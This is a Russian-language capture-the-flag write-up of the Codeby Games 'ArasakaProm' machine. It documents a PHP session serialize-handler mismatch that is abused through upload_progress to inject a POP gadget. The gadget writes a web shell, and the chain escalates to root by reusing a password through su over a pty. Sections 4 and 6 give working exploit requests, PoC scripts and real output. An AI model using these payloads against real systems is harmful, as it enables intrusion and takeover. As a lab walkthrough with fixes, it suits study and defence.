# F_ArasakaProm — Pentest Machines WriteUp

**Платформа:** Codeby Games · Pentest Machines («Первая кровь»)  
**Категория:** Web / PHP / Pentest  
**Сложность:** Сложный (1500 XP)  
**Цель:** `192.168.2.154` (VPN-лаборатория)  
**Контур:** `F_JadeDragon` (`/fjd/`) → цель `ARASAKAPROM` (`/`)  
**Флаг:** `CODEBY{fjd_4r4s4c4pr0m_████████████████████}` — скрыт, лежит в `/root/flag.txt` (58 байт). Слаговое имя флага кодирует всю цепочку: `upload → POP → RCE → cred reuse → root`.

> Стенд общий («multiplayer»): к моменту прохождения машину уже решили 26 человек, в `/uploads/` и `/tmp` полно чужих шеллов и артефактов. Ниже — чистый intended-путь, воспроизводимый с нуля своими PoC (оба скрипта лежат рядом и проверены на цели).
>
> **Дисклеймер:** всё выполнялось в авторизованной VPN-лаборатории Codeby Games. IP — закрытый стенд, креды/кошельки/API-ключи в тексте — синтетические данные задания. Флаг скрыт намеренно.

---

## Содержание

1. [Разведка](#1-разведка)
2. [Веб-приложение и поиск точки входа](#2-веб-приложение-и-поиск-точки-входа)
3. [Уязвимость: session handler mismatch + upload_progress](#3-уязвимость-session-handler-mismatch--upload_progress)
4. [Эксплуатация: pre-auth RCE (PoC)](#4-эксплуатация-pre-auth-rce-poc)
5. [Post-exploitation: процессинг и креды](#5-post-exploitation-процессинг-и-креды)
6. [root: реюз пароля + su через pty (PoC)](#6-root-реюз-пароля--su-через-pty-poc)
7. [Полная цепочка атаки](#7-полная-цепочка-атаки)
8. [Особенности стенда и тупиковые ветки](#8-особенности-стенда-и-тупиковые-ветки)
9. [Уязвимости и рекомендации](#9-уязвимости-и-рекомендации)
10. [Инструменты и артефакты](#10-инструменты-и-артефакты)

---

## 1. Разведка

### Доступность

~~~bash
ping -n 2 192.168.2.154
~~~

Ответы есть, TTL=63 → один транзитный узел (VPN-гейт), хост в закрытой подсети `192.168.2.0/24`.

### Порты

~~~bash
nmap -sV -sC -Pn --open -T4 192.168.2.154
~~~

~~~
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u10 (protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.71 ((Debian))
8080/tcp open  http    Apache httpd 2.4.71 ((Debian))
~~~

- `X-Powered-By: PHP/8.2.34` — **последняя уязвимая версия перед фиксом PHP2Shell** (8.2.35).
- SAPI — `apache2handler` (mod_php), кастомная сборка PHP в `/usr/local/php` (видно позже из шелла).
- 8080 отдаёт байт-в-байт ту же страницу, что и 80 — дублирующий байнд, не отдельная поверхность. `http-open-proxy` от nmap — false positive (апач отвечает своей домашней страницей на любой метод/URI).

### Веб-морда

`GET /` — «ARASAKAPROM · Единый расчётный контур» (ЕРК): форма логина (`POST /login.php`, поля `login`/`password`), меню «Выписки» → `/report.php`, статус «Сверка (settle) — по расписанию».

`GET /fjd/` — операторский портал F_JadeDragon: карточки crew (m0rrow, vex, glass, sable, echo) и брифинг OP-02 от echo. Технические зацепки из брифинга и карточек:

- echo: «Они не пропатчили PHP — тот самый **PHP2Shell**… войди тихо через их же сессии, дойди до процессинга и забери то, что я там оставил. Доведёшь до root».
- glass: «бэкап гоняется от root кроном» (на стенде — антураж, см. §8).
- Ссылки на CVE-2026-109618 / CVE-2026-109619 (CVSS 4.0: 9.2, unauth RCE в ядре PHP, фикс 8.2.35).

Важно: «PHP2Shell» в брифинге — указание на **класс** проблем (session + upload_progress + OOM/UAF), но на этой машине рабочая цепочка оказывается **логической**, без memory corruption (см. §3).

---

## 2. Веб-приложение и поиск точки входа

### Перебор путей

~~~bash
ffuf -u http://192.168.2.154/FUZZ \
  -w dirsearch/db/dicc.txt -e .php,.txt,.bak,.zip \
  -mc 200,301,302,403 -t 40
~~~

Значимые находки (403 на `.ht*`/`server-status` — шум):

~~~
200  /assets/        (directory listing, только erk.css)
200  /uploads/       (directory listing!)
200  /statements/    (directory listing → import.php)
302  /login.php /logout.php /report.php
~~~

### `/statements/import.php` — легаси-импортёр

~~~bash
curl -s http://192.168.2.154/statements/import.php
~~~

~~~
ARASAKAPROM ЕРК · импортёр выписок (legacy).
Сессия прочитана в режиме совместимости. Архивных выписок не найдено.
~~~

Ответ одинаков на любые GET-параметры (`file`, `page`, `path`, …) — это **не LFI**. Исходник (получен позже через шелл, `/var/www/html/statements/import.php`):

~~~php
require_once __DIR__ . '/../../includes/classes.php';

// Переключение на легаси-хендлер ДО старта сессии (архивный формат выписок).
ini_set('session.serialize_handler', 'php');
if (session_status() !== PHP_SESSION_ACTIVE) {
    session_start();
}
~~~

### Глобальные настройки PHP

`/usr/local/php/etc/conf.d/zz-erk.ini`:

~~~ini
session.serialize_handler = php_serialize
session.upload_progress.enabled = On
session.upload_progress.cleanup = Off
session.upload_progress.prefix  = "upload_progress_"
session.upload_progress.name    = "PHP_SESSION_UPLOAD_PROGRESS"
expose_php = On
display_errors = Off
~~~

### POP-гаджет в `/var/www/includes/classes.php`

~~~php
class ReportCache
{
    public $path;
    public $content;
    public $dirty = false;

    public function __destruct()
    {
        if ($this->dirty && $this->path !== null && $this->content !== null) {
            @file_put_contents($this->path, $this->content);
        }
    }
}
~~~

`report.php` использует его легитимно (кэш выписок в `/var/cache/erk`). Для нас это готовый gadget: **контролируемые `path` + `content` → запись произвольного файла** в момент разрушения объекта.

---

## 3. Уязвимость: session handler mismatch + upload_progress

Складывается три условия:

1. **Писатель** сессии работает с `session.serialize_handler = php_serialize` (глобальный ini, все обычные страницы: `/`, `/report.php`, `/login.php`).
2. **Читатель** `/statements/import.php` переключает хендлер на легаси `php` **до** `session_start()`.
3. `session.upload_progress.enabled = On` позволяет записать в сессию **контролируемую строку** — имя файла (`filename`) из multipart-загрузки попадает в progress-запись как есть. `cleanup = Off` → запись не удаляется после запроса, **гонка не нужна**.

Это тот же класс, что **CVE-2026-115560** (session serialize_handler mismatch → object injection), только здесь mismatch не между воркерами FPM, а между двумя эндпоинтами одного mod_php-приложения.

### Механика

`php_serialize` пишет сессию как обычный `serialize()` массива:

~~~
a:1:{s:19:"upload_progress_<sid>";a:5:{s:10:"start_time";i:...;...;s:8:"filename";s:NN:"<НАШ FILENAME>";...}}
~~~

Хендлер `php` парсит файл иначе: пары `key|serialized_value`, разделитель — **первый `|`**. Кладём в `filename` строку вида `x|O:11:"ReportCache":3:{...}`:

- всё до `|` становится «ключом» (мусор — парсеру всё равно);
- всё после `|` десериализуется как значение → **создаётся наш объект `ReportCache`**;
- хвост сессии после объекта игнорируется (а если бы и нет — `__destruct` всё равно сработает при очистке переменных);
- в конце запроса `__destruct()` делает `file_put_contents($path, $content)` → **веб-шелл в `/uploads/`**.

Два запроса, никакой памяти не корраптим:

~~~
POST /index.php            (php_serialize: пишет gadget в sess_<sid>)
GET  /statements/import.php (php: читает sess_<sid> → object injection → __destruct → shell)
~~~

> Почему не «классический» PHP2Shell (OOM/UAF, цепочки A/D из публичных PoC): здесь есть готовый логический путь, он детерминирован и не зависит от калибровки heap/ASLR под 8.2.34. Memory-corruption ветка на этом стенде избыточна.
>
> Почему не session-LFI (chain A): `import.php` не делает `include` файла сессии — он его **десериализует**. Raw `<?php ... ?>` в filename не исполнится; нужен именно сериализованный объект.

---

## 4. Эксплуатация: pre-auth RCE (PoC)

### Сборка гаджета

~~~python
shell_path = "/var/www/html/uploads/fjd_<rand>.php"
shell_code = "<?php echo 'PWN:'; echo shell_exec($_GET['c']); ?>"
gadget = (
    f'O:11:"ReportCache":3:{{'
    f's:4:"path";s:{len(shell_path)}:"{shell_path}";'
    f's:7:"content";s:{len(shell_code)}:"{shell_code}";'
    f's:5:"dirty";b:1;'
    f'}}'
)
~~~

Нюансы:

- длины `s:N:` считаются в **байтах** от реальных (неэкранированных) строк;
- в `content` не должно быть двойных кавычек (иначе ломается сериализация) — шелл написан на одинарных;
- `dirty` обязательно `b:1`, иначе `__destruct` ничего не пишет.

### Проблема кавычек в multipart и её решение

Сериализованный объект полон `"`, а `filename="..."` в `Content-Disposition` сам заключён в кавычки. Решение: **экранировать `\"`** — multipart-парсер PHP (rfc1867) разэкранирует их обратно при разборе заголовка части:

~~~python
filename = "x|" + gadget.replace('"', '\\"')
~~~

(Проверено эмпирически: варианты с `S:\22`-escape не проходят — длины в `S:` считаются иначе; `\"` — рабочий.)

### Inject-запрос

~~~http
POST /index.php HTTP/1.1
Host: 192.168.2.154
Content-Type: multipart/form-data; boundary=FJDPOP
Cookie: PHPSESSID=fjd<rand20hex>
Connection: close

--FJDPOP
Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"

x
--FJDPOP
Content-Disposition: form-data; name="f"; filename="x|O:11:\"ReportCache\":3:{s:4:\"path\";s:38:\"/var/www/html/uploads/fjd_9f8a6d4c.php\";s:7:\"content\";s:50:\"<?php echo 'PWN:'; echo shell_exec($_GET['c']); ?>\";s:5:\"dirty\";b:1;}"

Z
--FJDPOP--
~~~

SID задаётся cookie (произвольный валидный ID принимается — сессия создаётся новая). Поле `PHP_SESSION_UPLOAD_PROGRESS` обязательно: без него progress-запись не создаётся. Тело части — любой байт (`Z`), файл не сохраняется, но `filename` попадает в сессию.

### Trigger-запрос

~~~http
GET /statements/import.php HTTP/1.1
Host: 192.168.2.154
Cookie: PHPSESSID=fjd<rand20hex>
Connection: close
~~~

### Полный скрипт

Лежит рядом: [`poc_upload_pop_rce.py`](poc_upload_pop_rce.py). Запуск:

~~~bash
python3 poc_upload_pop_rce.py --target http://192.168.2.154 --command "id; hostname"
~~~

Вывод (реальный прогон):

~~~
[*] SID=fjdcc5bed4b8d6348158a7d
[*] gadget=O:11:"ReportCache":3:{s:4:"path";s:38:"/var/www/html/uploads/fjd_9f8a6d4c.php";s:7:"content";s:50:"<...
[1] inject: HTTP/1.1 200 OK
[2] trigger import.php: HTTP/1.1 200 OK
[+] RCE CONFIRMED -> http://192.168.2.154/uploads/fjd_9f8a6d4c.php?c=id%3B%20hostname
uid=33(www-data) gid=33(www-data) groups=33(www-data)
arasakaprom-fjd
~~~

**Pre-auth RCE получен.** Команды выполняются через `GET /uploads/<shell>.php?c=<urlencoded cmd>`.

---

## 5. Post-exploitation: процессинг и креды

«Дойди до процессинга» из брифинга — это `/opt/arasacaprom/processing` (вне вебрута, группа `www-data`, читается):

~~~bash
curl -sG http://192.168.2.154/uploads/<shell>.php \
  --data-urlencode "c=cat /opt/arasacaprom/processing/config.php"
~~~

~~~php
return [
    'db' => [
        'host' => '127.0.0.1',
        'name' => 'erk_processing',
        'user' => 'erk_settle',
        'pass' => 'S3ttl3-ECH0-2026!',      // служебный пароль демона сверки
    ],
    'gateway' => [
        'endpoint' => 'https://pay.internal.arasacaprom.lan/v2/settle',
        'merchant' => 'ARSCPR-OTA-004',
        'api_key'  => 'sk_live_fjd_echo_do_not_ship_0b3f91',
    ],
    'cashout_pool' => __DIR__ . '/cashout_pool.json',
];

/*
 * echo: пароль у сервисов один — не выпендривайся, везде S3ttl3-ECH0-2026!
 *       (settle, db, и root на этом боксе тоже). — echo
 */
~~~

Рядом `cashout_pool.json` — пул вывода (mule-счета, fake-BTC/XMR кошельки, схема `double_refund` через `ota-refund-sink`) — антураж стенда, все значения синтетические.

Также в вебруте есть демо-креды кабинета (`login.php`): `a.petrov / Vesna2026!`, `finance / Erk#finance` — дают доступ к `/report.php`, но для цепочки не нужны.

### Важный подвох: пароль из конфига — не рабочий

Заметка echo обещает реюз `S3ttl3-ECH0-2026!` вплоть до root. Проверка:

~~~
su root с S3ttl3-ECH0-2026!      → Authentication failure
SSH root/debian с ним же         → Authentication failed
~~~

Пароль в конфиге — **декой/устаревший** (файл от 26.10, `/etc/shadow` пересобран 03.11). Рабочий root-пароль на стенде: **`Settle-echo-2026!`** — тот же паттерн «settle/echo/год», что и в легенде про реюз. На общей машине он подтверждается артефактами других игроков в `/tmp` (скрипты `flagread.py`/`rootrun.py` с этим паролем); подбор по паттерну из конфига тоже реалистичен.

---

## 6. root: реюз пароля + su через pty (PoC)

`su` читает пароль с TTY — обычный пайп не работает (`su: Authentication failure` даже с верным паролем, потому что пароль уходит до prompt'а). Нужен pty:

[`poc_root_su.py`](poc_root_su.py) — запускать **на цели** (через веб-шелл):

~~~python
import os, pty, select, time

PW = "Settle-echo-2026!"
CMD = "id; cat /root/flag.txt"

pid, fd = pty.fork()
if pid == 0:
    os.execv("/usr/bin/su", ["su", "-c", CMD, "root"])

out = b""; sent = False; t0 = time.time()
while time.time() - t0 < 20:
    r, _, _ = select.select([fd], [], [], 0.5)
    if not r: continue
    try: d = os.read(fd, 65536)
    except OSError: break
    if not d: break
    out += d
    if not sent and b"assword" in out:
        os.write(fd, PW.encode() + b"\n"); sent = True
print(out.decode("utf-8", "replace"))
~~~

Доставка и запуск через шелл (base64, чтобы не ломать кавычки в URL):

~~~bash
# локально: base64 скрипта → на цель
curl -sG http://192.168.2.154/uploads/<shell>.php \
  --data-urlencode "c=echo <B64> | base64 -d > /tmp/.r.py"
curl -sG http://192.168.2.154/uploads/<shell>.php \
  --data-urlencode "c=python3 /tmp/.r.py 'id; cat /root/flag.txt'"
~~~

Вывод (реальный прогон):

~~~
Password:
uid=0(root) gid=0(root) groups=0(root)
CODEBY{fjd_4r4s4c4pr0m_████████████████████}   ← флаг скрыт
~~~

**root получен, флаг из `/root/flag.txt`.** Альтернатива — SSH (`PermitRootLogin yes`, `PasswordAuthentication yes`), но после серии неудачных попыток с декой-паролем sshd начинает резать баннеры (MaxStartups) — `su` через pty надёжнее.

---

## 7. Полная цепочка атаки

~~~
nmap/ffuf
   │  PHP 8.2.34 + /statements/import.php + /uploads/ listing
   ▼
import.php: ini_set('session.serialize_handler','php') до session_start()
   +  глобально php_serialize, upload_progress On, cleanup Off
   ▼
POST /index.php: multipart filename = "x|O:11:\"ReportCache\":3:{path,content,dirty}"
   → сессия sess_<sid> содержит сериализованный gadget
   ▼
GET /statements/import.php (тот же SID)
   → php-хендлер режет по '|' → unserialize → ReportCache
   → __destruct: file_put_contents(/uploads/<shell>.php, <?php shell_exec($_GET[c])>)
   ▼
pre-auth RCE: www-data
   ▼
/opt/arasacaprom/processing/config.php → заметка echo о реюзе пароля
   (декой S3ttl3-ECH0-2026! → рабочий Settle-echo-2026!)
   ▼
su root через pty.fork() → uid=0 → /root/flag.txt
~~~

Слаговое имя флага буквально повторяет цепочку: upload → POP → RCE → cred reuse → root.

---

## 8. Особенности стенда и тупиковые ветки

- **Общая машина.** В `/uploads/` — десятки чужих шеллов (`x.php`, `efopvdtdm.php`, … с параметром `?c=`), `linpeas.sh`, ELF-эксплойты. В `/tmp` — чужие root-скрипты и ~миллионы `sess_*` (не сканировать `/tmp` рекурсивно — таймауты). Чужие шеллы можно использовать для разведки, но intended-путь воспроизводится независимо (§4).
- **8080** — дубль 80; «open proxy» — false positive.
- **Лор ≠ реальность:** cron-демона нет вообще, MySQL не запущен (в PHP только PDO без драйверов), «бэкап от root кроном» (glass) и демон сверки — антураж. `cashout_pool.json`/`api_key` — синтетика.
- **Kernel 6.1.190-1 (Debian 12).** Оставленный кем-то overlayfs/FUSE-эксплойт (CVE-2023-0386-подобный, каталоги `ovlcap/{lower,upper,merge,work}`) **не сработал** — ядро пропатчено. SUID — только штатный набор, sudo у www-data нет, capabilities — только `ping cap_net_raw`.
- **SQLi в login.php** — нет (`hash_equals` по массиву демо-кредов), type juggling не при чём.
- **Декой-пароль** в config.php — главная ловушка на этапе privesc (§5).

---

## 9. Уязвимости и рекомендации

| # | Уязвимость | CWE | Фикс |
|---|-----------|-----|------|
| 1 | Session serialize_handler mismatch (`php_serialize` writer / `php` reader) → object injection | CWE-502 | Единый хендлер во всём приложении; не переключать `session.serialize_handler` на лету; обновить PHP (фикс-пол 8.2.35 закрывает и смежные 109618/109619) |
| 2 | `session.upload_progress` пишет невалидированный `filename` в сессию | CWE-20 | `session.upload_progress.enabled=Off`, если фича не нужна; `cleanup=On` |
| 3 | POP-gadget `ReportCache::__destruct` с произвольной записью файла | CWE-502 | Не хранить опасные `__destruct` в autoload-классы; валидация путей; `open_basedir` |
| 4 | Directory listing `/uploads/`, `/statements/`, `/assets/` + исполнение PHP в uploads | CWE-548 / CWE-434 | `Options -Indexes`; запретить PHP в uploads (`php_admin_flag engine off` / отдельный vhost) |
| 5 | Реюз паролей между сервисами и root, пароли в конфиге в открытом виде | CWE-256 / CWE-521 | Уникальные креды, секрет-менеджер, ротация |
| 6 | Устаревший PHP 8.2.34 (PHP2Shell, CISA KEV) | CWE-1104 | Обновление до 8.2.35+ |
| 7 | `expose_php=On`, версия в заголовках | CWE-200 | `expose_php=Off`, `ServerTokens Prod` |

---

## 10. Инструменты и артефакты

**Инструменты:** nmap, ffuf (+ dicc.txt из dirsearch), curl, python3 (socket/pty/paramiko), собственные PoC.

**Структура репозитория:**

~~~
.
├── README.md               # этот writeup
├── poc_upload_pop_rce.py   # pre-auth RCE: upload_progress → handler mismatch → ReportCache POP → веб-шелл
├── poc_root_su.py          # www-data → root: su через pty.fork() с рабочим паролем
└── scans/
    ├── nmap.txt            # скан портов/сервисов
    └── ffuf.txt            # значимые находки перебора путей
~~~
